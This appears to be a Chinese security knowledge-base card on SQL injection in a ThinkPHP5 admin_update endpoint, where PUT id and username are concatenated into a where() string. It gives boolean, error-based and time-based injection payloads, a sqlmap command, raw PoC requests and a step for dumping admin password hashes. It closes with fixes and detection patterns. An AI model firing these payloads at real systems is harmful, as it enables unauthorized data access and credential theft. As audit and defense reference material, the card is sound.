---
id: web-generic-sqli-thinkphp-db-where-string-concat-put-id-username
title: ThinkPHP5 Db::name()->where 直接字符串拼接 PUT id/username：id 无引号、username 单引号内双注入点
type: scenario
domain: web
path: web/generic/sqli
technique: thinkphp-db-where-string-concat-injection
aliases:
- ThinkPHP where 字符串拼接注入
- doUpdate SQL 注入
- admin_update 注入
- id 未加引号拼接
- input('put.') 双注入点
tags:
- php
- thinkphp
- sqli
- string-concat
- error-based
- time-based
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V809
  verified_at: '2026-11-15T09:35:12+08:00'
  notes: 已对照原文与全部38张截图核对；已按截图修正正文细节；未实际执行PoC，结果以原文截图为准
---

## 一句话结论

业务代码把用户输入直接拼进 `Db::name('admin')->where("id != $user_id AND username = '".$data['username']."'")` 的整段字符串条件，`$user_id` 未加引号落在数字上下文、`$data['username']` 落在单引号内；ThinkPHP 的字符串形式 where 会被当作原始条件片段拼入 SQL、不做参数绑定，两个 `input('put.')` 参数都可注入，sqlmap 可报错/布尔/时间盲注。

## 原理

- ThinkPHP5 的查询构造器只有在使用数组条件（如 `where('id', $id)`、`where(['id'=>$id])`）时才走参数绑定/转义；传给 `where()` 的字符串会被当作原始条件片段（等价 whereRaw）直接拼接到 SQL 里。
- 该方法的拼接方式：
  `$is_have = Db::name('admin')->where("id != $user_id AND username = '".$data['username']."'")->value('id');`
  其中 `$user_id = input('put.id')`、`$data['username'] = input('put.username')`，二者均未做 intval/过滤。
- `$user_id` 直接出现在 `id != $user_id`，没有引号包裹，属于表达式位置：可以闭合为任意布尔表达式、子查询或报错/时间函数。
- `$data['username']` 位于单引号内：用 `'` 闭合后可接 `OR`/`AND` 任意条件，再用 `#` 或 `-- ` 注释收尾。
- `input()` 辅助函数的默认过滤器为空（原文跟进确认），不经过 htmlspecialchars 等处理，因此引号、括号、函数名都能原样进入 SQL。
- 该接口同时存在未授权调用问题（见关联卡），未登录即可注入；原文用 sqlmap 在 id、username 两个参数上均确认了注入（boolean/error/time-based 三类 payload 全部命中），后端为 MySQL >= 5.0。

## 触发条件

- 目标为 ThinkPHP5 应用，业务代码用字符串拼接构造 where 条件，且拼接变量来自 `input()`。
- 注入接口可达（该例中后台控制器未鉴权，未登录可访问）。
- 数据库为 MySQL（报错注入可用 updatexml/extractvalue；不可回显时可用 SLEEP 时间盲注）。

## 利用步骤

1. 确认接口未鉴权可直接访问：`/admin/admin/admin_update`。
2. 对 `id` 参数注入：`id=(SELECT (CASE WHEN (2241=2241) THEN 1 ELSE (SELECT 2241 UNION SELECT 6073) END))&username=1`（布尔/子查询），`id=1 AND (SELECT 6840 FROM (SELECT(SLEEP(5)))sfj)&username=1`（时间盲注）。
3. 对 `username` 参数注入：先闭合单引号再注释，如 `id=1&username=1') OR 9512=9512#`；报错注入可用 `id=1&username=1' AND (SELECT 7010 FROM (SELECT COUNT(*),CONCAT(0x716b787071,(SELECT (ELT(7010=7010,1))),0x71717171,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- -`。
4. 用 sqlmap 直接跑双参数确认并导出数据：

```bash
sqlmap -u "http://target/admin/admin/admin_update" \
  --data="id=1&username=1" --dbms=mysql -p id,username
```

5. 读取 admin 表用户名/密码哈希后离线爆破或直接利用同接口改密（见关联卡）。

## PoC

```http
PUT /admin/admin/admin_update HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

id=1 AND (SELECT 6840 FROM (SELECT(SLEEP(5)))sfj)&username=1
```

```http
PUT /admin/admin/admin_update HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

id=1&username=1') OR 9512=9512#
```

原文 sqlmap 输出把参数位置标记为 PUT（`Parameter: id (PUT)`、`#1* (PUT)`），三类 payload 分别对应 boolean-based blind、error-based（FLOOR 报错）与 time-based blind，均验证通过。

## 变体与关联

- 变体：`$user_id` 若被 intval 强转则只剩 username 一处注入；若 where 改为数组形式则两处都失效。
- 关联：同一 `doUpdate()` 因 `_initialize()` 不判空而可未授权访问，直接用请求参数改任意管理员密码：`web-generic-auth-thinkphp-admin-initialize-session-null-unauth-password-update`。
- 关联：库内其他 ThinkPHP 条件拼接注入（`where['raw']` 拼接、TP3 order 数组 key 注入）手法相同，但 sink 是框架解析器/业务 raw 片段，本卡 sink 是业务层 where 整串拼接。

## 检测与防御

- 开发：改用数组条件或参数绑定（`where('id', $id)` / `where(['id'=>$id])`），禁止把变量插值进 where 字符串；数字参数强制 intval，字符串参数用 bind。
- 审计：全局搜索 `->where("` 与 `->where('` 中出现 `$` 变量的位置，追踪变量是否来自 `input()`/`request()`；同时检查该方法是否在未鉴权控制器中。
- 检测：SQL 日志/WAF 关注 id、username 参数中的子查询、`SLEEP(`、`updatexml(`、`extractvalue(`、`CASE WHEN` 等特征；非登录状态访问后台 update 方法后紧跟异常 SQL 属高危信号。
